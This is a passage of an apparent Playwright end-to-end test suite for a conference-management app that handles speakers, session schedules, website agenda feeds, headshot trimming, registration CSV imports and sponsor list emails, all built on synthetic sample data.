    expect(await s.page.evaluate(() => /Page 2 of/.test(document.querySelector('#app-people .v2-pager').innerText)), 'Next did not go to page 2');
    await s.page.selectOption('#app-people .v2-pager select', '10'); await s.page.waitForTimeout(600);
    expect(await n() === 10, 'Per Page 10 did not show 10');
    await s.page.selectOption('#app-people .v2-pager select', '0'); await s.page.waitForTimeout(600);
    expect(await n() > 25, 'Per Page All did not show everyone');
    /* merge: open Linna (the one with the email and the invitation) and merge Linna Zhu into her */
    await s.page.evaluate(() => [...document.querySelectorAll('#app-people .v2-count')].find(b => /Prospects/.test(b.innerText)).click()); await s.page.waitForTimeout(800);
    await s.page.evaluate(() => [...document.querySelectorAll('#app-people .v2-table tbody tr')].find(r => /Invited Nov 4/.test(r.innerText)).click()); await s.page.waitForTimeout(1500);
    expect(await s.page.evaluate(() => /Same Person Twice/.test(document.getElementById('hq-pane').innerText) && /Linna Zhu/.test(document.querySelector('#hq-pane .v2-merge-l').innerText)), 'the likely duplicate was not offered for merging');
    await s.page.evaluate(() => { const b = [...document.querySelectorAll('#hq-pane .v2-merge-l button')][0]; b.click(); b.click(); }); await s.page.waitForTimeout(2500);
    const docs = await s.page.evaluate(async () => { const db = await window.claude.use('db'); return { a: (await db.doc('people/linna-a').get()).data(), b: (await db.doc('people/linna-b').get()).data() }; });
    expect(docs.a.n === 'Linna Zhu' && docs.a.e === 'lzhu@example.org' && docs.a.t === 'Principal', 'the kept record did not take the fuller name and the missing title: ' + JSON.stringify(docs.a));
    expect(docs.a.st.nola.invite === 'invited' && /Amy: Invite them/.test(docs.a.st.nola.pnote || ''), 'the invitation or the note was lost in the merge: ' + JSON.stringify(docs.a.st));
    expect(docs.b.gone === true && docs.b.mergedInto === 'linna-a', 'the other record was not retired');
    expect(await s.page.evaluate(() => [...document.querySelectorAll('#app-people .v2-table tbody tr')].filter(r => /Linna/.test(r.innerText)).length) === 1, 'both Linnas still show');
    await s.page.evaluate(() => window.__hqUndo.undo()); await s.page.waitForTimeout(2500);
    const back = await s.page.evaluate(async () => { const db = await window.claude.use('db'); return { a: (await db.doc('people/linna-a').get()).data(), b: (await db.doc('people/linna-b').get()).data() }; });
    expect(back.a.n === 'Linna' && !back.b.gone && back.b.n === 'Linna Zhu', 'Undo did not put both records back: ' + JSON.stringify(back));
    await s.page.evaluate(() => { localStorage.setItem('hq.people.v2', '0'); localStorage.removeItem('hq.people.v2per'); });
    noErrors(s.errs); await s.close();
  });

  /* 15. The website's agenda: only the General Sessions segments marked On Website go to feeds/website-agenda */
  await check('General Sessions reaches the website agenda a segment at a time', async () => {
    const s = await open(opts());
    await s.page.evaluate(async () => { const db = await window.claude.use('db');
      await db.doc('people/gs-spk').set({ i: 'gs-spk', n: 'Gail Speaker', e: 'gail@example.org', t: 'CTO', c: 'Sample Bank', thumb: 'data:image/png;base64,iVBORw0KGgo=',
        bio: '<p>Gail leads technology at Sample Bank.</p>\r\n\r\n\r\nWrite to her at gail@example.org or mailto:g.s@bank.com today!  She speaks often.', nt: { a: 'private note' },
        st: { nola: { on: true, role: 'speaker', ses: ['gs-g1'] } } });
      await db.doc('schedule/gs-nola').set({ start: '09:00', end: '16:30', items: [
        { id: 'g1', kind: 'Keynote', title: 'The Year Ahead', desc: 'Where the industry goes next.', dur: 45, people: [{ id: 'gs-spk', role: 'Speaker' }] },
        { id: 'g2', kind: 'Break', title: 'Networking Break', dur: 20, people: [] }] }); });
    await s.page.waitForTimeout(3000); await s.page.reload(); await s.page.waitForTimeout(5000);
    await s.page.evaluate(() => window.__hqGo('gs')); await s.page.waitForTimeout(4000);
    expect(!(s.store['feed-website-agenda']), 'the running order reached the website before anything was marked');
    const tick = n => s.page.evaluate(n => { const c = [...document.querySelectorAll('#app-gs .gs-item')][n]; const b = [...c.querySelectorAll('label')].find(l => /On Website/.test(l.textContent)).querySelector('input'); b.click(); }, n);
    await tick(0); await s.page.waitForTimeout(5000);
    let f = ((s.store['feed-website-agenda'] || {}).doc || {}).summits || {};
    let gs = f.nola && f.nola.gs;
    expect(gs && gs.sessions.length === 1 && gs.sessions[0].title === 'The Year Ahead' && gs.sessions[0].start === '9:00 AM', 'only the marked segment should be on the website: ' + JSON.stringify(f).slice(0, 300));
    const p = gs.sessions[0].people[0];
    expect(p && p.name === 'Gail Speaker' && p.company === 'Sample Bank' && p.photo && !('email' in p) && !JSON.stringify(f).includes('gail@'), 'the speaker was not written right, or an email went out: ' + JSON.stringify(p));
    /* CN-036: the bio goes too, as plain text with no email address in it (MyMISMO's View Bio) */
    expect(p.bio === 'Gail leads technology at Sample Bank.\n\nShe speaks often.' && !JSON.stringify(f).includes('private note'), 'the bio was not written as plain text: ' + JSON.stringify(p.bio));
    /* a bio changed on People reaches the website without opening General Sessions again */
    await s.page.evaluate(() => window.__hqGo('people')); await s.page.waitForTimeout(1500);
    await s.page.evaluate(async () => { const db = await window.claude.use('db'); const d = (await db.doc('people/gs-spk').get()).data(); d.bio = 'A new bio.\n\nSecond paragraph.'; await db.doc('people/gs-spk').set(d); });
    await s.page.waitForTimeout(5000);
    const nb = (((((s.store['feed-website-agenda'] || {}).doc || {}).summits || {}).nola || {}).gs || {}).sessions[0].people[0].bio;
    expect(nb === 'A new bio.\n\nSecond paragraph.', 'a new bio on People did not reach the website: ' + JSON.stringify(nb));
    await s.page.evaluate(() => window.__hqGo('gs')); await s.page.waitForTimeout(2000);
    await s.page.evaluate(() => [...document.querySelectorAll('#gs-acts button')].find(b => /Mark All for the Website/.test(b.textContent)).click());
    await s.page.waitForTimeout(5000);
    gs = ((((s.store['feed-website-agenda'] || {}).doc || {}).summits || {}).nola || {}).gs;
    expect(gs && gs.sessions.length === 2 && gs.sessions[1].start === '9:45 AM', 'Mark All did not put every segment on: ' + JSON.stringify(gs || {}).slice(0, 200));
    expect(/2 of 2/.test(await s.page.evaluate(() => document.querySelector('#app-gs .gs-strip').textContent)), 'the On the Website Agenda figure is wrong');
    await tick(0); await tick(1); await s.page.waitForTimeout(5000);
    expect(!((((s.store['feed-website-agenda'] || {}).doc || {}).summits || {}).nola), 'unticking every segment did not take the running order off');
    noErrors(s.errs); await s.close();
  });

  /* 31. Bullets in a session description: pasted from an email, the Bullets button, and "- " (Amy, Nov 23) */
  await check('Session descriptions keep bullets pasted from an email', async () => {
    const s = await open(opts());
    await s.page.evaluate(async () => { const db = await window.claude.use('db');
      await db.doc('schedule/gs-nola').set({ start: '09:00', end: '16:30', items: [
        { id: 'g1', kind: 'Presentation', title: 'UMDP Updates', desc: '', dur: 45, web: true, people: [] }] }); });
    await s.page.waitForTimeout(3000); await s.page.reload(); await s.page.waitForTimeout(5000);
    await s.page.evaluate(() => window.__hqGo('gs')); await s.page.waitForTimeout(4000);
    const paste = (html, plain) => s.page.evaluate(([html, plain]) => { const ta = document.querySelector('#app-gs .gs-desc'); ta.focus(); ta.setSelectionRange(ta.value.length, ta.value.length);
      const dt = new DataTransfer(); if (html) dt.setData('text/html', html); dt.setData('text/plain', plain);
      ta.dispatchEvent(new ClipboardEvent('paste', { clipboardData: dt, bubbles: true, cancelable: true })); return ta.value; }, [html, plain]);
    /* Outlook's way: list paragraphs with a hidden symbol */
    let v = await paste('<html><body><p class=MsoNormal>Including developments related to:</p>' +
      '<p class=MsoListParagraph style="mso-list:l0 level1 lfo1"><span style="mso-list:Ignore">\u00b7<span>&nbsp;&nbsp;</span></span>Desktop Underwriter data specifications</p>' +
      '<p class=MsoListParagraph style="mso-list:l0 level1 lfo1"><span style="mso-list:Ignore">\u00b7<span>&nbsp;&nbsp;</span></span>The Uniform Closing Dataset (UCD) v2.0</p></body></html>', 'x');
    expect(v === 'Including developments related to:\n\u2022 Desktop Underwriter data specifications\n\u2022 The Uniform Closing Dataset (UCD) v2.0',
      'Outlook bullets did not come in: ' + JSON.stringify(v));
    /* a list (Gmail and most others), with one inside it */
    await s.page.evaluate(() => { const ta = document.querySelector('#app-gs .gs-desc'); ta.value = ''; });
    v = await paste('<div>Topics:</div><ul><li>One</li><li>Two<ul><li>Two a</li></ul></li></ul><ol><li>First</li><li>Second</li></ol>', 'x');
    expect(v === 'Topics:\n\u2022 One\n\u2022 Two\n   \u25e6 Two a\n1. First\n2. Second', 'a pasted list did not keep its bullets: ' + JSON.stringify(v));
    /* the Bullets button, on and off */
    v = await s.page.evaluate(() => { const ta = document.querySelector('#app-gs .gs-desc'); ta.value = 'Intro\nAlpha\nBeta'; ta.focus(); ta.setSelectionRange(7, 14);
      document.querySelector('#app-gs .gs-bul').click(); const a = ta.value; ta.setSelectionRange(7, 18); document.querySelector('#app-gs .gs-bul').click(); return [a, ta.value]; });
    expect(v[0] === 'Intro\n\u2022 Alpha\n\u2022 Beta' && v[1] === 'Intro\nAlpha\nBeta', 'the Bullets button did not work: ' + JSON.stringify(v));
    /* "- " at the start of a line */
    await s.page.evaluate(() => { const ta = document.querySelector('#app-gs .gs-desc'); ta.value = 'Intro\n'; ta.focus(); ta.setSelectionRange(6, 6); });
    await s.page.keyboard.type('- Gamma');
    await s.page.waitForTimeout(5000);
    v = await s.page.evaluate(() => document.querySelector('#app-gs .gs-desc').value);
    expect(v === 'Intro\n\u2022 Gamma', 'typing - and a space did not make a bullet: ' + JSON.stringify(v));
    const sd = ((s.store.schedule || {}).docs || {})['schedule/gs-nola'];
    expect(sd && sd.items[0].desc === 'Intro\n\u2022 Gamma', 'the description was not saved with its bullets: ' + JSON.stringify(sd && sd.items[0]));
    const gs = ((((s.store['feed-website-agenda'] || {}).doc || {}).summits || {}).nola || {}).gs;
    expect(gs && gs.sessions[0].desc === 'Intro\n\u2022 Gamma', 'the website did not get the bullets: ' + JSON.stringify(gs && gs.sessions[0]));
    noErrors(s.errs); await s.close();
  });

  /* 32. A speaker dragged from one segment to another moves there (Amy, Nov 24) */
  await check('A speaker drags from one segment to another', async () => {
    const s = await open(opts());
    await s.page.evaluate(async () => { const db = await window.claude.use('db');
      await db.doc('people/mv-spk').set({ i: 'mv-spk', n: 'Morgan Mover', e: 'morgan@example.org', c: 'Sample Bank', st: { nola: { on: true, role: 'speaker', ses: ['gs-a1'] } } });
      await db.doc('schedule/gs-nola').set({ start: '09:00', end: '16:30', items: [
        { id: 'a1', kind: 'Keynote', title: 'Opening', dur: 30, people: [{ id: 'mv-spk', role: 'Moderator' }] },
        { id: 'a2', kind: 'Panel', title: 'The Panel', dur: 45, people: [] },
        { id: 'a3', kind: 'Presentation', title: 'Closing', dur: 30, people: [] }] }); });
    await s.page.waitForTimeout(3000); await s.page.reload(); await s.page.waitForTimeout(5000);
    await s.page.evaluate(() => window.__hqGo('gs')); await s.page.waitForTimeout(4000);
    const drag = (fromTitle, toTitle, ctrl) => s.page.evaluate(([fromTitle, toTitle, ctrl]) => {
      const card = t => [...document.querySelectorAll('#app-gs .gs-item')].find(x => x.querySelector('.gs-title').value === t);
      const chip = card(fromTitle).querySelector('.gs-chip'), to = card(toTitle), dt = new DataTransfer();
      chip.dispatchEvent(new DragEvent('dragstart', { bubbles: true, cancelable: true, dataTransfer: dt }));
      to.dispatchEvent(new DragEvent('dragover', { bubbles: true, cancelable: true, dataTransfer: dt, ctrlKey: ctrl }));
      to.dispatchEvent(new DragEvent('drop', { bubbles: true, cancelable: true, dataTransfer: dt, ctrlKey: ctrl }));
      chip.dispatchEvent(new DragEvent('dragend', { bubbles: true, dataTransfer: dt })); }, [fromTitle, toTitle, !!ctrl]);
    const who = () => s.page.evaluate(() => [...document.querySelectorAll('#app-gs .gs-item')].map(c => c.querySelector('.gs-title').value + ':' +
      [...c.querySelectorAll('.gs-chip')].map(x => x.querySelector('.nm').textContent + '/' + x.querySelector('select').value).join(',')));
    await drag('Opening', 'The Panel'); await s.page.waitForTimeout(1500);
    let w = await who();
    expect(w.join('|') === 'Opening:|The Panel:Morgan Mover/Moderator|Closing:', 'the speaker did not move with their role: ' + w.join(' | '));
    await drag('The Panel', 'Closing', true); await s.page.waitForTimeout(1500);
    w = await who();
    expect(w.join('|') === 'Opening:|The Panel:Morgan Mover/Moderator|Closing:Morgan Mover/Moderator', 'holding Ctrl did not keep them on both: ' + w.join(' | '));
    await s.page.waitForTimeout(4000);
    const sd = ((s.store.schedule || {}).docs || {})['schedule/gs-nola'];
    expect(sd && sd.items.map(i => (i.people || []).map(p => p.id).join(',')).join('|') === '|mv-spk|mv-spk', 'the move was not saved: ' + JSON.stringify(sd && sd.items.map(i => i.people)));
    const ses = await s.page.evaluate(() => { const p = window.__people.all().find(x => x.i === 'mv-spk'); return p && p.st && p.st.nola; });
    expect(ses && !ses.ses.includes('gs-a1') && ses.ses.includes('gs-a2') && ses.ses.includes('gs-a3'), 'their sessions on People did not follow: ' + JSON.stringify(ses));
    noErrors(s.errs); await s.close();
  });

  /* 33. A headshot with a plain frame around it comes in with the frame cut off (Jonna, Nov 24) */
  await check('Headshot frames are cut off', async () => {
    const s = await open(opts());
    const r = await s.page.evaluate(async () => {
      const mk = (frame) => { const c = document.createElement('canvas'); c.width = 400; c.height = 500; const g = c.getContext('2d');
        g.fillStyle = '#ffffff'; g.fillRect(0, 0, 400, 500); g.fillStyle = '#336699';
        if (frame) g.fillRect(60, 60, 280, 380); else g.fillRect(0, 0, 400, 500);
        g.fillStyle = '#ffeecc'; g.beginPath(); g.arc(200, 200, 60, 0, 7); g.fill(); return c.toDataURL('image/png'); };
      const dims = src => new Promise(res => { const i = new Image(); i.onload = () => res([i.naturalWidth, i.naturalHeight]); i.src = src; });
      const framed = await window.__shotTrim(mk(true), 1000, 0.9), plain = await window.__shotTrim(mk(false), 1000, 0.9);
      return { framed: await dims(framed), plain: await dims(plain) };
    });
    expect(Math.abs(r.framed[0] - 280) <= 4 && Math.abs(r.framed[1] - 380) <= 4, 'the white frame was not cut off: ' + JSON.stringify(r));
    expect(r.plain[0] === 400 && r.plain[1] === 500, 'a picture with no frame was cropped: ' + JSON.stringify(r));
    /* someone on a white backdrop (their shoulders reach the bottom) is not cropped */
    const cut = await s.page.evaluate(async () => { const c = document.createElement('canvas'); c.width = 400; c.height = 500; const g = c.getContext('2d');
      g.fillStyle = '#fff'; g.fillRect(0, 0, 400, 500); g.fillStyle = '#223344'; g.fillRect(80, 300, 240, 200); g.beginPath(); g.arc(200, 220, 80, 0, 7); g.fill();
      const out = await window.__shotTrim(c.toDataURL('image/png'), 1000, 0.9);
      return await new Promise(res => { const i = new Image(); i.onload = () => res([i.naturalWidth, i.naturalHeight]); i.src = out; }); });
    expect(cut[0] === 400 && cut[1] === 500, 'a person on a white backdrop was cropped: ' + JSON.stringify(cut));
    noErrors(s.errs); await s.close();
  });

  /* 46. Final on a segment sends it to MISMO Media for its LinkedIn graphic (Amy, Dec 1, 2026) */
  await check('A Final segment reaches MISMO Media for its LinkedIn graphic', async () => {
    const s = await open(opts());
    await s.page.evaluate(async () => { const db = await window.claude.use('db');
      await db.doc('people/fx-a').set({ i: 'fx-a', n: 'Pat Panel', e: 'pat@example.org', t: 'CTO', c: 'Sample Bank', thumb: 'data:image/png;base64,iVBORw0KGgo=',
        st: { nola: { on: true, role: 'speaker', ses: ['gs-p1'] } } });
      await db.doc('people/fx-b').set({ i: 'fx-b', n: 'Lee Lender', e: 'lee@example.org', t: 'SVP', c: 'Sample Lending', st: { nola: { on: true, role: 'speaker', ses: ['gs-p1'] } } });
      await db.doc('schedule/gs-nola').set({ start: '09:00', end: '16:30', items: [
        { id: 'p1', kind: 'Panel', title: 'Data That Moves', dur: 45, people: [{ id: 'fx-a', role: 'Moderator' }, { id: 'fx-b', role: 'Panelist' }] },
        { id: 'p2', kind: 'Keynote', title: 'Not Ready Yet', dur: 30, people: [] }] }); });
    await s.page.waitForTimeout(3000); await s.page.reload(); await s.page.waitForTimeout(5000);
    await s.page.evaluate(() => window.__hqGo('gs')); await s.page.waitForTimeout(4000);
    expect(!s.store['feed-session-graphics'], 'something went to MISMO Media before anything was final');
    const tick = n => s.page.evaluate(n => { const c = [...document.querySelectorAll('#app-gs .gs-item')][n];
      [...c.querySelectorAll('label')].find(l => /^Final/.test(l.textContent.trim())).querySelector('input').click(); }, n);
    await tick(0); await s.page.waitForTimeout(5000);
    const g = () => (((s.store['feed-session-graphics'] || {}).doc || {}).sessions) || {};
    let e = g()['nola|gs-p1'];
    expect(e && Object.keys(g()).length === 1 && e.title === 'Data That Moves' && e.part === 'General Sessions' && e.start === '9:00 AM' && e.end === '9:45 AM' && e.summit.id === 'nola' && e.final && e.sig,
      'the final segment did not reach MISMO Media: ' + JSON.stringify(g()).slice(0, 400));
    expect(e.people.length === 2 && e.people[0].name === 'Pat Panel' && e.people[0].title === 'CTO' && e.people[0].company === 'Sample Bank' && e.people[0].role === 'Moderator'
      && e.people[0].hasPhoto && e.people[0].photo && e.people[1].hasPhoto === false && !JSON.stringify(e).includes('@'),
      'the speakers are not right, or an email went out: ' + JSON.stringify(e.people));
    const lab = await s.page.evaluate(() => [...document.querySelectorAll('#app-gs .gs-finalpick')][0].textContent.trim());
    expect(/Final \(1 Headshot Missing\)/.test(lab), 'the missing headshot does not show on the mark: ' + lab);
    /* a change after Final follows, with a new fingerprint */
    const sig0 = e.sig;
    await s.page.evaluate(() => { const t = [...document.querySelectorAll('#app-gs .gs-title')][0]; t.value = 'Data That Moves Markets'; t.dispatchEvent(new Event('input', { bubbles: true })); t.dispatchEvent(new Event('change', { bubbles: true })); });
    await s.page.waitForTimeout(5000);
    e = g()['nola|gs-p1'];
    expect(e && e.title === 'Data That Moves Markets' && e.sig !== sig0, 'a change after Final did not reach MISMO Media: ' + JSON.stringify(e && { t: e.title, sig: e.sig, sig0 }));
    /* unticked, it is taken out */
    await tick(0); await s.page.waitForTimeout(5000);
    expect(Object.keys(g()).length === 0, 'unticking Final did not take it out: ' + JSON.stringify(g()).slice(0, 200));
    noErrors(s.errs); await s.close();
  });

  /* 16. A sponsor's event app step: Vanessa's, and it ticks */
  await check('Sponsors have an event app step for Vanessa', async () => {
    const store = { 'portal-applications': { docs: { 'P-1': { appNo: 'P-1', company: 'Sample Sponsor Co', contactEmail: 'pat@sponsor.example', contactName: 'Pat Sponsor', status: 'Approved', level2027: 'GOLD', event: 'Winter 2027', opportunity: 'Breakfast' } } } };
    const s = await open(opts({ store }));
    await s.page.evaluate(() => window.__hqGo('people')); await s.page.waitForTimeout(4000);
    await s.page.evaluate(() => [...document.querySelectorAll('#app-people .v2-count')].find(b => /Sponsors/.test(b.innerText)).click()); await s.page.waitForTimeout(800);
    const next = await s.page.evaluate(() => { const r = [...document.querySelectorAll('#app-people .v2-table tbody tr')].find(r => /Sample Sponsor|Pat Sponsor/.test(r.innerText)); return r ? r.innerText : ''; });
    expect(/Vanessa/.test(next) && /event app/.test(next) && !/on the agenda/i.test(next.replace(/On the Event App/i, '')), 'the sponsor did not show Vanessa\'s event app step: ' + next);
    await s.page.evaluate(() => [...document.querySelectorAll('#app-people .v2-table tbody tr')].find(r => /Sample Sponsor|Pat Sponsor/.test(r.innerText)).click()); await s.page.waitForTimeout(1500);
    await s.page.evaluate(() => [...document.querySelectorAll('#hq-pane button')].find(b => /Mark On the Event App/.test(b.textContent)).click()); await s.page.waitForTimeout(2500);
    const after = await s.page.evaluate(() => [...document.querySelectorAll('#app-people .v2-table tbody tr')].find(r => /Sample Sponsor|Pat Sponsor/.test(r.innerText)).innerText);
    expect(/All set/.test(after), 'marking the sponsor on the event app did not finish their steps: ' + after);
    noErrors(s.errs); await s.close();
  });

  /* 17. The Schedule's facilitator choices come from the MMS's published list */
  await check('Facilitator choices come from the MMS', async () => {
    const s = await open(opts({ store: { config: { docs: { 'config/people': { facilitators: [{ name: 'Erin Bittenbender' }, { name: 'Zara Newfac' }] } } } } }));
    await s.page.route('**/mms/facilitators.json*', r => r.fulfill({ contentType: 'application/json',
      body: JSON.stringify({ source: 'MMS', facilitators: [{ name: 'Erin Bittenbender' }, { name: 'Zara Newfac' }] }) }));
    await s.page.reload(); await s.page.waitForTimeout(5000);
    const pool = await s.page.evaluate('FAC_POOL.slice()');
    expect(pool.indexOf('Zara') >= 0 && pool.indexOf('Erin') >= 0, 'the MMS facilitators did not reach the Schedule: ' + JSON.stringify(pool));
    noErrors(s.errs); await s.close();
  });

  /* 18. The Aptify registration email (daily since Nov 20) loads itself into Registration */
  await check('The daily Aptify registration email loads itself', async () => {
    const H = 'registration_id,name,company,email,format,order_date,reg_revenue,title,company_type,paid_comp,member_class,meeting_id,meeting,meeting_date,status';
    const csv = [H,
      '1001,Ann Lender,Sample Bank,ann@bank.example,In-Person,2026-10-01,899.00,CTO,Independent Mortgage Bank,Paid,Member,82690,MISMO Winter Summit,2027-01-11,SHIPPED',
      '1002,Tom Tech,Tech Co,tom@tech.example,Virtual,2026-10-20,199.00,VP,Technology Solution Provider,Paid,Member,83115,MISMO Winter Summit Virtual,2027-01-11,SHIPPED',
      '1003,Gone Person,Gone Co,gone@x.example,In-Person,2026-10-21,899.00,,Other,Paid,Member,82690,MISMO Winter Summit,2027-01-11,CANCELLED',
      '9001,Pat Prior,Sample Bank,pat@bank.example,In-Person,2025-10-01,799.00,CEO,Independent Mortgage Bank,Paid,Member,80957,MISMO Summit 2026 Winter,2026-01-12,SHIPPED',
      '7001,Fall Only,Fall Co,f@x.example,In-Person,2026-07-01,500.00,,Other,Paid,Member,81726,MISMO Fall Summit,2026-08-24,SHIPPED'].join('\r\n');
    const store = { 'feed-registration-pull': { doc: { name: 'SummitHQ_Registration.csv', subject: 'Summit HQ Registration Pull', receivedAt: '2026-10-30T11:02:00Z', csv } } };
    const s = await open(opts({ store }));
    await s.page.evaluate(() => window.__hqGo('reg')); await s.page.waitForTimeout(5000);
    const d = await s.page.evaluate(async () => { const db = await window.claude.use('db'); const x = await db.doc('registration/nola').get(); return x.exists ? x.data() : null; });
    expect(d && d.current && d.current.rows.length === 2, 'this year\'s registrants did not load (the cancelled one must stay out): ' + JSON.stringify(d && d.current).slice(0, 300));
    expect(d.prior && d.prior.rows.length === 1, 'last year\'s registrants did not load: ' + JSON.stringify(d.prior).slice(0, 200));
    const ci = d.current.cols.indexOf('category'), cats = d.current.rows.map(r => r[ci]).sort().join('|');
    expect(cats === 'Lender/Servicer|Tech Provider', 'categories were not given: ' + cats);
    const w = (d.weekly || []).find(r => r.summit_year === 2027 && r.report_date === '2026-10-30');
    expect(w && w.total_registered === 2 && w.in_person === 1 && w.virtual === 1 && w.registration_revenue === 1098, 'that Friday\'s row was not added: ' + JSON.stringify(w));
    expect(d.files && d.files.pull && d.files.pull.receivedAt === '2026-10-30T11:02:00Z', 'the email was not marked as taken in');
    expect((d.weekly || []).filter(r => r.summit_year === 2027 && r.weeks_prior === w.weeks_prior).length === 1, 'the week was added twice');
    /* Nov 20: Download Excel saves the list as it shows */
    await s.page.evaluate(() => window.__hqGo('reg')); await s.page.waitForTimeout(1500);
    await s.page.evaluate(() => [...document.querySelectorAll('#rg-list .ws-seg button')].find(b => b.dataset.format === 'Virtual').click()); await s.page.waitForTimeout(500);
    const [xl] = await Promise.all([s.page.waitForEvent('download', { timeout: 8000 }).catch(() => null),
      s.page.evaluate(() => { const b = [...document.querySelectorAll('#rg-list button')].find(x => x.textContent === 'Download Excel'); if (b) b.click(); return !!b; })]);
    expect(xl && /Registrants .*\.xlsx$/.test(xl.suggestedFilename()), 'the registrant list did not download as Excel: ' + (xl && xl.suggestedFilename()));
    if (xl) { const buf = require('fs').readFileSync(await xl.path()); const txt = buf.toString('latin1');
      expect(buf[0] === 0x50 && buf[1] === 0x4b && /Tom Tech/.test(txt) && !/Ann Lender/.test(txt) && /Registrants/.test(txt) && /<v>199<\/v>/.test(txt), 'the Excel file is not the filtered list'); }
    /* Dec 10 (CN-454): the MISMO Member column, its filter and its note are there; with no Member 360 answer it shows a dash, never a wrong Member */
    const mm = await s.page.evaluate(() => ({ th: [...document.querySelectorAll('#rg-list th')].map(x => x.textContent), sel: !!document.querySelector('#rg-list select[aria-label="MISMO Member"]'), note: (document.getElementById('rg-unmatched') || {}).textContent || '', cells: [...document.querySelectorAll('#rg-list tbody tr')].map(r => (r.children[4] || {}).textContent) }));
    expect(mm.th.indexOf('MISMO Member') === mm.th.indexOf('Category') + 1 && mm.sel && mm.note.length > 0 && !mm.cells.some(x => x === 'Member'), 'the MISMO Member column or filter is wrong: ' + JSON.stringify(mm));
    if (xl) { const t2 = require('fs').readFileSync(await xl.path()).toString('latin1'); expect(/MISMO Member/.test(t2), 'Excel lacks MISMO Member'); }
    /* Dec 11 (CN-463): the name matches Vanessa listed are in the page */
    { const src = require('fs').readFileSync(require('path').join(__dirname, '..', 'index.html'), 'utf8'); expect(['fanniemaeresidential', 'freddiemacresidential', 'ice:', 'vantagescore', 'atlanticbaymortgagegroup', 'gbcfunding', 'trextidgewellresultsexperience', 'innovis', 'a360inc', 'ameriprisebankfsb', 'neighborsfederalcreditunion'].every(k => src.indexOf(k) > 0) && /byId\.has\(cid\)/.test(src), 'the Member 360 name matches (CN-463) are missing'); }
    await s.page.evaluate(() => [...document.querySelectorAll('#rg-list .ws-seg button')].find(b => b.dataset.format === '').click());
    /* Nov 20: the report comes daily; a Tuesday fills the week ending that Friday and leaves last Friday's row as it was */
    await s.page.evaluate(async c => { const db = await window.claude.use('db'); await db.doc('feeds/registration-pull').set({ name: 'SummitHQ_Registration.csv', receivedAt: '2026-11-03T11:02:00Z', csv: c }); },
      csv + '\r\n1004,New Person,New Co,n@x.example,In-Person,2026-11-02,899.00,,Other,Paid,Member,82690,MISMO Winter Summit,2027-01-11,SHIPPED');
    await s.page.waitForTimeout(800); await s.page.evaluate(() => window.__regPullNow()); await s.page.waitForTimeout(2500);
    const d2 = await s.page.evaluate(async () => { const db = await window.claude.use('db'); const x = await db.doc('registration/nola').get(); return x.exists ? x.data() : null; });
    const fri = (d2.weekly || []).find(r => r.summit_year === 2027 && r.weeks_prior === w.weeks_prior), tue = (d2.weekly || []).find(r => r.summit_year === 2027 && r.report_date === '2026-11-03');
    expect(fri && fri.total_registered === 2 && tue && tue.weeks_prior === w.weeks_prior - 1 && tue.total_registered === 3 && d2.current.rows.length === 3,
      'a daily report did not fill this week\'s row while keeping last Friday\'s: ' + JSON.stringify({ fri, tue }));
    await s.page.waitForTimeout(4000);
    const sl = await s.page.evaluate(async () => { const db = await window.claude.use('db'); const x = await db.doc('feeds/sponsor-list').get(); return x.exists ? x.data() : null; });
    const win = ((sl && sl.summits) || []).find(x => x.venue === 'nola');
    expect(win && win.firstSend === '2026-11-20' && win.people.length === 3 && !JSON.stringify(win.people).includes('@'), 'the sponsors\' list does not start the Friday of week 7, or carries emails: ' + JSON.stringify(win).slice(0, 300));
    noErrors(s.errs); await s.close();
  });

  /* 19. The sponsors' weekly list: Kelly's wording, the finished email in the feed, and what was sent */
  await check('The sponsors\' weekly list wording and sent record', async () => {
    const H = 'registration_id,name,company,email,format,order_date,reg_revenue,title,company_type,paid_comp,member_class,meeting_id,meeting,meeting_date,status';
    const csv = [H,
      '1001,Ann Lender,Sample Bank,ann@bank.example,In-Person,2026-10-01,899.00,CTO,Independent Mortgage Bank,Paid,Member,82690,MISMO Winter Summit,2027-01-11,SHIPPED',
      '1002,Tom Tech,Tech Co,tom@tech.example,Virtual,2026-10-20,199.00,VP,Technology Solution Provider,Paid,Member,83115,MISMO Winter Summit Virtual,2027-01-11,SHIPPED'].join('\r\n');
    const store = {
      'feed-registration-pull': { doc: { name: 'SummitHQ_Registration.csv', subject: 'Summit HQ Registration Pull', receivedAt: '2026-10-30T11:02:00Z', csv } },
      'sponsor-email': { docs: { 'sponsor-email/main': { subject: 'MISMO {summit} List for Sponsors', body: 'Hello sponsors,\n\nWe have {count} registrants as of {asof}.' } } },
      'feed-sponsor-list-sent': { doc: { runs: [{ at: '2026-10-30T16:02:00Z', venue: 'nola', summit: 'Winter', subject: 'Last Friday', html: '<p>Hi</p>',
        list: '﻿Company,Name\r\nSample Bank,Ann Lender\r\n', to: [{ company: 'Sample Sponsor Co', name: 'Pat Sponsor', email: 'pat@sponsor.example' }] }] } }
    };
    const s = await open(opts({ store }));
    await s.page.evaluate(() => window.__hqGo('reg')); await s.page.waitForTimeout(9000);
    const feed = async () => s.page.evaluate(async () => { const db = await window.claude.use('db'); const x = await db.doc('feeds/sponsor-list').get(); return x.exists ? x.data() : null; });
    let win = (((await feed()) || {}).summits || []).find(x => x.venue === 'nola');
    expect(win && /^MISMO .+ List for Sponsors$/.test(win.subject || ''), 'the feed does not carry Kelly\'s subject: ' + (win && win.subject));
    const h = String(win.html || '');
    expect(h.includes('We have 2 registrants') && h.includes('Kelly Bradshaw') && h.includes('unable to provide email addresses') && !h.includes('{count}') && !h.includes('Amy Moses'),
      'the finished email is not right: ' + h.replace(/<[^>]+>/g, ' ').replace(/\s+/g, ' ').slice(0, 400));
    expect(await s.page.locator('#rg-acts button[data-jump="rg-spon"]').count() === 1 && await s.page.locator('#rg-acts button[data-jump="rg-champ"]').count() === 1, 'the buttons to the two cards are not at the top of Registration');
    const txt = await s.page.locator('#rg-spon').innerText();
    expect(/Weekly List to Sponsors/.test(txt) && /Next Send/i.test(txt) && /November 20/.test(txt), 'the card does not show the schedule: ' + txt.slice(0, 300));
    expect(await s.page.locator('#rg-spon iframe').count() >= 1, 'no preview of the email');
    /* what went: open the Friday, see who got it */
    await s.page.locator('#rg-spon .sp-run').first().click();
    const sent = await s.page.locator('#sp-sent').innerText();
    expect(/Sample Sponsor Co/.test(sent) && /pat@sponsor\.example/.test(sent), 'the sent record does not show who got it: ' + sent.slice(0, 300));
    /* Kelly changes the wording and saves; the feed follows */
    await s.page.fill('#sp-subject', 'Your {summit} Registrants');
    await s.page.locator('#rg-spon button', { hasText: 'Save' }).first().click();
    await s.page.waitForTimeout(7000);
